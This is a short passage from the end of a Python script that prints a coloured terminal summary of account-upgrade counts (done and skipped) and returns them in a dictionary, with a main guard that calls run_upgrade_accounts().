                f"  Manager / Done  : {GREEN_BRIGHT}{done_count:<12}{RESET}",
                f"  Skipped         : {YELLOW_BR}{implanted_skipped:<12}{RESET}",
            ],
            border_color=GREEN_BRIGHT,
        )
        wait_for_enter()

    return {
        "total": total,
        "done": done_count,
        "skipped": implanted_skipped,
        "upgraded_accounts": upgraded_accounts,
    }


if __name__ == "__main__":
    run_upgrade_accounts()